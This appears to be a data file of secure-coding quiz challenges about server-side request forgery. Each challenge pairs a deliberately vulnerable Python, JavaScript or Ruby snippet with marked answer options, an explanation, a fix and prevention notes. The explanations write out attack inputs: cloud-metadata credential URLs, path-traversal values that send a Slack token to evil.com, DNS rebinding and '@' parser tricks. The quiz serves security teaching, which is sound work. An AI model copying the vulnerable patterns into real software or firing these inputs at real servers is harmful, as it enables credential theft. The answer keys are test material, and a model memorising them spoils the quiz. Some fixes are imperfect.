const CHALLENGES_D10_SET2 = [
  {
    id: "d10_08",
    day: 10,
    order: 8,
    title: "URL Preview Service",
    language: "python",
    difficulty: 1,
    category: "ssrf",
    code: `import requests
from flask import Flask, request, jsonify
from bs4 import BeautifulSoup

app = Flask(__name__)

@app.route('/api/preview', methods=['POST'])
@login_required
def url_preview():
    """Generate a preview card for a shared URL."""
    url = request.json.get('url')

    if not url or not url.startswith('http'):
        return jsonify({"error": "Invalid URL"}), 400

    resp = requests.get(url, timeout=5)
    soup = BeautifulSoup(resp.text, 'html.parser')

    title = soup.find('title')
    og_image = soup.find('meta', property='og:image')
    og_desc = soup.find('meta', property='og:description')

    return jsonify({
        "title": title.string if title else None,
        "image": og_image['content'] if og_image else None,
        "description": og_desc['content'] if og_desc else None
    })`,
    vulnerableLine: 16,
    options: [
      { text: "SSRF — the server fetches any URL including internal services and cloud metadata", correct: true },
      { text: "XSS via reflected title and description in the response", correct: false },
      { text: "Missing URL scheme validation allows file:// protocol", correct: false },
      { text: "No vulnerability — the URL is validated to start with http", correct: false }
    ],
    explanation: "The server fetches any user-supplied URL with no restrictions on the destination. An attacker can request http://169.254.169.254/latest/meta-data/ to steal AWS credentials, http://localhost:8080/admin to access internal services, or http://10.0.0.1/ to scan the internal network. The http prefix check is trivially bypassed since all these URLs start with http.",
    inputTrace: "request.json['url'] → url.startswith('http') (passes for all http URLs) → requests.get(url) — server fetches any HTTP target",
    trap: "The startswith('http') check looks like URL validation but it only ensures the URL is HTTP — it doesn't restrict the destination. Internal IPs, localhost, link-local addresses, and cloud metadata endpoints all use HTTP.",
    fix: `import requests
import ipaddress
from urllib.parse import urlparse
from flask import Flask, request, jsonify
from bs4 import BeautifulSoup

app = Flask(__name__)
BLOCKED_RANGES = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('169.254.0.0/16'),
]

@app.route('/api/preview', methods=['POST'])
@login_required
def url_preview():
    url = request.json.get('url')

    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https'):
        return jsonify({"error": "Invalid scheme"}), 400

    import socket
    try:
        resolved_ip = ipaddress.ip_address(socket.getaddrinfo(parsed.hostname, None)[0][4][0])
    except (socket.gaierror, ValueError):
        return jsonify({"error": "Cannot resolve host"}), 400

    if any(resolved_ip in net for net in BLOCKED_RANGES) or resolved_ip.is_loopback:
        return jsonify({"error": "Blocked destination"}), 403

    resp = requests.get(url, timeout=5, allow_redirects=False)
    soup = BeautifulSoup(resp.text, 'html.parser')

    title = soup.find('title')
    og_image = soup.find('meta', property='og:image')
    og_desc = soup.find('meta', property='og:description')

    return jsonify({
        "title": title.string if title else None,
        "image": og_image['content'] if og_image else None,
        "description": og_desc['content'] if og_desc else None
    })`,
    filename: "url_preview",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — submit http://169.254.169.254/latest/meta-data/iam/security-credentials/ to steal AWS IAM credentials. <strong>Business impact:</strong> Cloud credential theft leads to full AWS account compromise. Internal service access bypasses network segmentation.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Submit URLs for 169.254.169.254, localhost, 10.0.0.1, and verify all are blocked.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Resolve the hostname and check the IP against a blocklist of private/reserved ranges before fetching. Disable redirects (or re-validate after each redirect). Use an HTTP proxy that enforces egress rules.</div>`,
  },

  {
    id: "d10_09",
    day: 10,
    order: 9,
    title: "Webhook Delivery Service",
    language: "javascript",
    difficulty: 2,
    category: "ssrf",
    code: `const express = require('express');
const axios = require('axios');
const crypto = require('crypto');
const router = express.Router();

router.post('/api/webhooks/register', auth, (req, res) => {
  const { url, events } = req.body;

  if (!url.startsWith('https://')) {
    return res.status(400).json({ error: 'HTTPS required' });
  }

  const id = crypto.randomUUID();
  db.webhooks.create({ id, url, events, userId: req.user.id });

  res.json({ webhookId: id });
});

router.post('/internal/webhooks/deliver', internalAuth, async (req, res) => {
  const { webhookId, payload } = req.body;
  const webhook = await db.webhooks.findById(webhookId);

  const signature = crypto.createHmac('sha256', webhook.secret)
    .update(JSON.stringify(payload)).digest('hex');

  try {
    await axios.post(webhook.url, payload, {
      headers: { 'X-Webhook-Signature': signature },
      timeout: 10000,
      maxRedirects: 5
    });
    res.json({ delivered: true });
  } catch (err) {
    res.json({ delivered: false, error: err.message });
  }
});

module.exports = router;`,
    vulnerableLine: 25,
    options: [
      { text: "SSRF via redirects — HTTPS-registered webhook URL can redirect to internal targets", correct: true },
      { text: "No vulnerability — the webhook URL is validated as HTTPS at registration", correct: false },
      { text: "HMAC signature verification is missing on the delivery endpoint", correct: false },
      { text: "Information disclosure via error messages in delivery response", correct: false }
    ],
    explanation: "The webhook URL is validated as HTTPS at registration, but maxRedirects: 5 allows the external HTTPS URL to redirect (301/302) to an internal HTTP target like http://169.254.169.254/ or http://localhost:8080/admin. The HTTPS check at registration time is bypassed at delivery time via redirect.",
    inputTrace: "Register: https://attacker.com/hook (passes check) → Deliver: axios.post follows redirect → 302 to http://169.254.169.254/ → internal request made",
    trap: "The HTTPS requirement at registration looks like proper validation. But the redirect policy at delivery time is what matters. The attacker controls the redirect target from their server, and can change it at any time after registration.",
    fix: `router.post('/internal/webhooks/deliver', internalAuth, async (req, res) => {
  const { webhookId, payload } = req.body;
  const webhook = await db.webhooks.findById(webhookId);

  const signature = crypto.createHmac('sha256', webhook.secret)
    .update(JSON.stringify(payload)).digest('hex');

  try {
    const response = await axios.post(webhook.url, payload, {
      headers: { 'X-Webhook-Signature': signature },
      timeout: 10000,
      maxRedirects: 0,  // No redirects
      validateStatus: (status) => status < 400,
      beforeRedirect: (options) => {
        // If using redirects, validate each hop
        const url = new URL(options.href);
        if (!url.protocol.startsWith('https')) {
          throw new Error('Redirect to non-HTTPS blocked');
        }
      }
    });
    res.json({ delivered: true });
  } catch (err) {
    res.json({ delivered: false, error: 'Delivery failed' });
  }
});`,
    filename: "webhook_service",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — register a webhook pointing to your server, return a 302 to the metadata endpoint. The redirect changes on demand. <strong>Business impact:</strong> Cloud credential theft via metadata SSRF, internal service access, network reconnaissance. The HMAC signature even proves requests came from your server.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Register a webhook URL that 302-redirects to http://169.254.169.254/ and verify the delivery is blocked.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Set maxRedirects: 0 or validate each redirect destination. Resolve IPs and check against blocklists before connecting. Use an egress proxy. Re-validate the URL scheme and destination on every delivery, not just registration.</div>`,
  },

  {
    id: "d10_10",
    day: 10,
    order: 10,
    title: "Image Proxy for Avatars",
    language: "ruby",
    difficulty: 1,
    category: "ssrf",
    code: `class AvatarsController < ApplicationController
  def proxy
    image_url = params[:url]

    unless image_url =~ /\\Ahttps?:\\/\\//
      return render json: { error: 'Invalid URL' }, status: :bad_request
    end

    uri = URI.parse(image_url)
    response = Net::HTTP.get_response(uri)

    if response.is_a?(Net::HTTPSuccess)
      send_data response.body,
        type: response.content_type,
        disposition: 'inline'
    else
      head :not_found
    end
  rescue URI::InvalidURIError
    render json: { error: 'Invalid URL' }, status: :bad_request
  end
end`,
    vulnerableLine: 9,
    options: [
      { text: "SSRF — server fetches any URL, exposing cloud metadata and internal services", correct: true },
      { text: "No vulnerability — URL is validated with a regex", correct: false },
      { text: "Content-Type spoofing via proxied response", correct: false },
      { text: "Missing authentication on the proxy endpoint", correct: false }
    ],
    explanation: "The regex only validates that the URL starts with http:// or https://, then Net::HTTP fetches whatever target the user specifies. An attacker uses http://169.254.169.254/latest/meta-data/iam/security-credentials/ for AWS credential theft or http://internal-api:3000/admin for internal access. The response body is returned directly.",
    inputTrace: "params[:url] → regex check (http/https prefix only) → URI.parse → Net::HTTP.get_response → response.body sent to client",
    trap: "The regex validation and URI.parse look like proper URL handling. But validating the scheme without validating the destination is insufficient. The proxy returns the full response body, making this an open proxy into the internal network.",
    fix: `require 'resolv'
require 'ipaddr'

PRIVATE_RANGES = [
  IPAddr.new('10.0.0.0/8'), IPAddr.new('172.16.0.0/12'),
  IPAddr.new('192.168.0.0/16'), IPAddr.new('127.0.0.0/8'),
  IPAddr.new('169.254.0.0/16'), IPAddr.new('::1/128'),
].freeze

ALLOWED_CONTENT_TYPES = %w[image/jpeg image/png image/gif image/webp].freeze

class AvatarsController < ApplicationController
  def proxy
    image_url = params[:url]
    uri = URI.parse(image_url)

    unless %w[http https].include?(uri.scheme)
      return render json: { error: 'Invalid URL' }, status: :bad_request
    end

    resolved = Resolv.getaddress(uri.host)
    ip = IPAddr.new(resolved)

    if PRIVATE_RANGES.any? { |range| range.include?(ip) }
      return render json: { error: 'Blocked destination' }, status: :forbidden
    end

    response = Net::HTTP.get_response(uri)

    unless response.is_a?(Net::HTTPSuccess) &&
           ALLOWED_CONTENT_TYPES.include?(response.content_type)
      return head :not_found
    end

    send_data response.body, type: response.content_type, disposition: 'inline'
  end
end`,
    filename: "avatars_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — pass any internal URL as the image_url parameter. The full response is proxied back to the attacker. <strong>Business impact:</strong> Full internal network visibility. Cloud credentials theft. The image proxy becomes an open proxy into the production network.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Request proxy for http://169.254.169.254/, http://localhost/, and http://10.0.0.1/ and verify all are blocked.</div><div class="prevention-item"><strong>Prevention at scale:</strong> DNS-resolve the hostname and validate the IP is not in private/reserved ranges. Allowlist content types. Limit response size. Use an egress proxy with network-level controls. Consider a dedicated image proxy service (imgproxy, Thumbor) with built-in SSRF protection.</div>`,
  },

  {
    id: "d10_11",
    day: 10,
    order: 11,
    title: "Health Check Aggregator",
    language: "python",
    difficulty: 2,
    category: "ssrf",
    code: `import requests
import socket
import ipaddress
from flask import Flask, request, jsonify
from urllib.parse import urlparse

app = Flask(__name__)

BLOCKED_RANGES = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('169.254.0.0/16'),
]

@app.route('/api/healthcheck', methods=['POST'])
@admin_required
def check_service():
    url = request.json.get('url')
    parsed = urlparse(url)

    resolved_ip = socket.gethostbyname(parsed.hostname)
    ip = ipaddress.ip_address(resolved_ip)

    for network in BLOCKED_RANGES:
        if ip in network:
            return jsonify({"error": "Internal addresses blocked"}), 403

    resp = requests.get(url, timeout=5)
    return jsonify({"status": resp.status_code, "latency_ms": resp.elapsed.total_seconds() * 1000})`,
    vulnerableLine: 30,
    options: [
      { text: "DNS rebinding bypass — hostname resolves to public IP during check, then to internal IP during fetch", correct: true },
      { text: "No vulnerability — private IP ranges are properly blocked", correct: false },
      { text: "Missing HTTPS requirement for health checks", correct: false },
      { text: "Response body leaks internal service details", correct: false }
    ],
    explanation: "The code resolves the hostname and checks the IP, then passes the original URL to requests.get(). Between the two DNS lookups (one explicit, one by the HTTP library), the attacker's DNS server can return a different IP — first a public address to pass the check, then an internal address (e.g., 169.254.169.254) for the actual request. This is classic DNS rebinding.",
    inputTrace: "socket.gethostbyname('evil.com') → 1.2.3.4 (passes check) → requests.get('http://evil.com/') → DNS again → 169.254.169.254",
    trap: "This code implements proper SSRF protection with IP range blocking. The developer clearly understood the threat. But the TOCTOU gap between DNS resolution and the HTTP request allows DNS rebinding, where the attacker controls what IP a hostname resolves to and can change it between lookups.",
    fix: `import requests
import socket
import ipaddress
from flask import Flask, request, jsonify
from urllib.parse import urlparse

app = Flask(__name__)

BLOCKED_RANGES = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('169.254.0.0/16'),
]

def is_ip_blocked(ip_str):
    ip = ipaddress.ip_address(ip_str)
    return any(ip in net for net in BLOCKED_RANGES)

@app.route('/api/healthcheck', methods=['POST'])
@admin_required
def check_service():
    url = request.json.get('url')
    parsed = urlparse(url)

    resolved_ip = socket.gethostbyname(parsed.hostname)

    if is_ip_blocked(resolved_ip):
        return jsonify({"error": "Internal addresses blocked"}), 403

    # Connect to the resolved IP, not the hostname — eliminates DNS rebinding
    pinned_url = url.replace(parsed.hostname, resolved_ip)
    resp = requests.get(
        pinned_url, timeout=5,
        headers={'Host': parsed.hostname},
        allow_redirects=False
    )
    return jsonify({"status": resp.status_code, "latency_ms": resp.elapsed.total_seconds() * 1000})`,
    filename: "health_check",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Medium — requires an attacker-controlled DNS server with low TTL, but DNS rebinding frameworks automate this. <strong>Business impact:</strong> Bypasses all SSRF protections. Access to cloud metadata, internal APIs, and service discovery despite proper IP filtering.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Set up a DNS rebinding test domain that alternates between public and private IPs and verify the request is blocked.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Pin the resolved IP for the actual connection (replace hostname with IP, set Host header). Disable redirects or re-validate after each redirect. Use an egress proxy that pins DNS at the network level. Consider a DNS resolver that refuses to return private IPs for external domains.</div>`,
  },

  {
    id: "d10_12",
    day: 10,
    order: 12,
    title: "Slack Integration Proxy",
    language: "javascript",
    difficulty: 2,
    category: "ssrf",
    code: `const express = require('express');
const axios = require('axios');
const router = express.Router();

const SLACK_API_BASE = 'https://slack.com/api';

router.post('/api/integrations/slack/proxy', auth, async (req, res) => {
  const { method, params } = req.body;

  if (!method || typeof method !== 'string') {
    return res.status(400).json({ error: 'Method required' });
  }

  const slackToken = await getSlackToken(req.user.orgId);

  try {
    const response = await axios.post(
      \`\${SLACK_API_BASE}/\${method}\`,
      { ...params, token: slackToken },
      { timeout: 10000 }
    );
    res.json(response.data);
  } catch (err) {
    res.status(502).json({ error: 'Slack API error' });
  }
});

module.exports = router;`,
    vulnerableLine: 17,
    options: [
      { text: "SSRF via path traversal — method parameter can escape the Slack API base URL", correct: true },
      { text: "No vulnerability — the base URL is hardcoded to Slack's API", correct: false },
      { text: "Token exposure via the proxy forwarding credentials", correct: false },
      { text: "Missing rate limiting on the proxy endpoint", correct: false }
    ],
    explanation: "The method parameter is concatenated into the URL without validation. An attacker sends method='../../evil.com/steal' or method='chat.postMessage?token=x&_=//evil.com/' to redirect the request. With method='../../../169.254.169.254/latest/meta-data/', the URL resolves to the metadata endpoint. The Slack token is also sent to the attacker-controlled destination.",
    inputTrace: "req.body.method → `${SLACK_API_BASE}/${method}` → '../../' path traversal escapes the base URL → axios.post sends request + token to attacker's server",
    trap: "The SLACK_API_BASE constant looks like it pins all requests to Slack's API. The developer assumed method would be something like 'chat.postMessage'. But URL path traversal with ../ escapes the base path entirely.",
    fix: `const ALLOWED_METHODS = new Set([
  'chat.postMessage', 'chat.update', 'channels.list',
  'users.list', 'users.info', 'reactions.add',
  'conversations.list', 'conversations.info'
]);

router.post('/api/integrations/slack/proxy', auth, async (req, res) => {
  const { method, params } = req.body;

  if (!method || !ALLOWED_METHODS.has(method)) {
    return res.status(400).json({ error: 'Invalid method' });
  }

  // Double-check: no slashes, dots only as method separator
  if (!/^[a-zA-Z]+\\.[a-zA-Z]+$/.test(method)) {
    return res.status(400).json({ error: 'Invalid method format' });
  }

  const slackToken = await getSlackToken(req.user.orgId);

  try {
    const response = await axios.post(
      \`\${SLACK_API_BASE}/\${method}\`,
      { ...params, token: slackToken },
      { timeout: 10000, maxRedirects: 0 }
    );
    res.json(response.data);
  } catch (err) {
    res.status(502).json({ error: 'Slack API error' });
  }
});`,
    filename: "slack_proxy",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — path traversal in URLs is well-understood. The Slack OAuth token is sent to the attacker's target. <strong>Business impact:</strong> Slack token theft enables full workspace access — read messages, impersonate users, exfiltrate data. SSRF to internal services via the proxy.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send method="../../evil.com/" and verify the request is not sent to evil.com.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Allowlist valid API methods. Validate method format with a strict regex (no slashes, dots, or special characters). Never concatenate user input into URLs. Use URL parsing to verify the final destination before sending.</div>`,
  },

  {
    id: "d10_13",
    day: 10,
    order: 13,
    title: "PDF Report Generator",
    language: "ruby",
    difficulty: 1,
    category: "ssrf",
    code: `require 'wicked_pdf'

class ReportsController < ApplicationController
  before_action :authenticate_user!

  def generate
    report_data = current_user.reports.find(params[:id])
    header_url = params[:header_image] || default_header_url

    html = render_to_string(
      template: 'reports/pdf',
      locals: {
        report: report_data,
        header_image: header_url,
        generated_at: Time.now
      }
    )

    pdf = WickedPdf.new.pdf_from_string(html)

    send_data pdf,
      filename: "report_#{report_data.id}.pdf",
      type: 'application/pdf'
  end
end`,
    vulnerableLine: 19,
    options: [
      { text: "SSRF via PDF renderer — the header_image URL is fetched server-side by wkhtmltopdf", correct: true },
      { text: "No vulnerability — the report data is scoped to current_user", correct: false },
      { text: "Path Traversal in the PDF filename", correct: false },
      { text: "Missing authorization check on report access", correct: false }
    ],
    explanation: "WickedPdf uses wkhtmltopdf, which renders HTML to PDF by actually loading all referenced resources (images, CSS, scripts). The user-controlled header_image URL is embedded in the HTML and fetched by wkhtmltopdf. An attacker sets it to http://169.254.169.254/latest/meta-data/ — the response appears rendered in the PDF.",
    inputTrace: "params[:header_image] → embedded in HTML template → wkhtmltopdf fetches the URL server-side → response content rendered into the PDF",
    trap: "The image URL looks like a simple customization option. But PDF rendering engines fetch URLs from the server's perspective, not the client's. This is an indirect SSRF where the attacker reads the response through the generated PDF document.",
    fix: `class ReportsController < ApplicationController
  before_action :authenticate_user!

  ALLOWED_HEADERS = {
    'default' => '/assets/report_header.png',
    'minimal' => '/assets/report_header_minimal.png',
    'branded' => '/assets/report_header_branded.png',
  }.freeze

  def generate
    report_data = current_user.reports.find(params[:id])
    header_key = params[:header_style] || 'default'
    header_path = ALLOWED_HEADERS[header_key] || ALLOWED_HEADERS['default']

    html = render_to_string(
      template: 'reports/pdf',
      locals: {
        report: report_data,
        header_image: header_path,
        generated_at: Time.now
      }
    )

    pdf = WickedPdf.new.pdf_from_string(
      html,
      enable_local_file_access: false,
      disable_external_links: true
    )

    send_data pdf,
      filename: "report_#{report_data.id}.pdf",
      type: 'application/pdf'
  end
end`,
    filename: "reports_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — set header_image to the metadata URL, download the PDF, read the credentials rendered as text. <strong>Business impact:</strong> Cloud credential theft via metadata endpoint. Internal service data exfiltration through the PDF. Difficult to detect because the SSRF happens inside a PDF rendering subprocess.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Set header_image to http://169.254.169.254/ and verify the PDF does not contain metadata content.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Never embed user-controlled URLs in HTML that will be rendered server-side. Use an allowlist for asset references. Configure wkhtmltopdf with --disable-external-links and --enable-local-file-access=false. Run PDF generation in a network-isolated sandbox.</div>`,
  },

  {
    id: "d10_14",
    day: 10,
    order: 14,
    title: "GraphQL Schema Fetcher",
    language: "python",
    difficulty: 2,
    category: "ssrf",
    code: `import requests
from flask import Flask, request, jsonify
from urllib.parse import urlparse

app = Flask(__name__)
ALLOWED_HOSTS = ['api.github.com', 'graphql.example.com', 'api.stripe.com']

@app.route('/api/graphql/introspect', methods=['POST'])
@admin_required
def introspect_schema():
    endpoint = request.json.get('endpoint')
    parsed = urlparse(endpoint)

    if parsed.hostname not in ALLOWED_HOSTS:
        return jsonify({"error": "Host not in allowlist"}), 403

    if parsed.scheme != 'https':
        return jsonify({"error": "HTTPS required"}), 400

    introspection_query = {"query": "{ __schema { types { name } } }"}
    headers = {"Content-Type": "application/json"}

    auth_header = request.json.get('auth_header')
    if auth_header:
        headers['Authorization'] = auth_header

    resp = requests.post(endpoint, json=introspection_query, headers=headers, timeout=10)
    return jsonify(resp.json())`,
    vulnerableLine: 26,
    options: [
      { text: "SSRF via URL with credentials — attacker embeds internal target as username:password in an allowed host URL", correct: true },
      { text: "No vulnerability — only allowlisted hosts are permitted", correct: false },
      { text: "Authorization header forwarding leaks credentials", correct: false },
      { text: "Missing rate limiting on schema introspection", correct: false }
    ],
    explanation: "The hostname check uses urlparse, but URLs support embedded credentials: https://169.254.169.254@api.github.com/. Python's urlparse returns api.github.com as hostname (passing the check), but some HTTP libraries resolve the authority differently, or the attacker uses https://api.github.com@evil.com/ where urlparse sees api.github.com as the username and evil.com as the host. Additionally, requests follows redirects by default, so an allowed host returning a 302 to an internal URL bypasses the check entirely.",
    inputTrace: "endpoint = 'https://api.github.com@evil.com/' → urlparse().hostname varies by parser → requests.post follows redirects → reaches internal target",
    trap: "The allowlist-based approach is the right idea, and checking both host and scheme shows security awareness. But URL parsing ambiguities and redirect following undermine the check. The @ character in URLs creates a username component that different parsers interpret differently.",
    fix: `import requests
from flask import Flask, request, jsonify
from urllib.parse import urlparse

app = Flask(__name__)
ALLOWED_HOSTS = {'api.github.com', 'graphql.example.com', 'api.stripe.com'}

@app.route('/api/graphql/introspect', methods=['POST'])
@admin_required
def introspect_schema():
    endpoint = request.json.get('endpoint')
    parsed = urlparse(endpoint)

    # Reject URLs with credentials/port/fragments
    if parsed.username or parsed.password or '@' in (parsed.netloc or ''):
        return jsonify({"error": "Invalid URL format"}), 400

    if parsed.hostname not in ALLOWED_HOSTS:
        return jsonify({"error": "Host not in allowlist"}), 403

    if parsed.scheme != 'https':
        return jsonify({"error": "HTTPS required"}), 400

    introspection_query = {"query": "{ __schema { types { name } } }"}
    headers = {"Content-Type": "application/json"}

    auth_header = request.json.get('auth_header')
    if auth_header:
        headers['Authorization'] = auth_header

    resp = requests.post(
        endpoint, json=introspection_query,
        headers=headers, timeout=10,
        allow_redirects=False
    )
    return jsonify(resp.json())`,
    filename: "graphql_fetcher",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Medium — URL parsing tricks require knowledge of parser inconsistencies, but they are well-documented. Redirect-based bypass is easier. <strong>Business impact:</strong> Bypasses the allowlist to reach internal services. The auth_header may be forwarded to attacker-controlled servers via redirects, leaking API credentials.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send endpoint='https://api.github.com@evil.com/' and 'https://allowed.com/' (which 302s to internal) — verify both are blocked.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Reject URLs containing @ in the netloc. Disable redirects. Validate the final resolved IP against a blocklist. Use a URL parser that normalizes authority before comparison. Consider per-host API clients instead of a generic proxy.</div>`,
  },
];
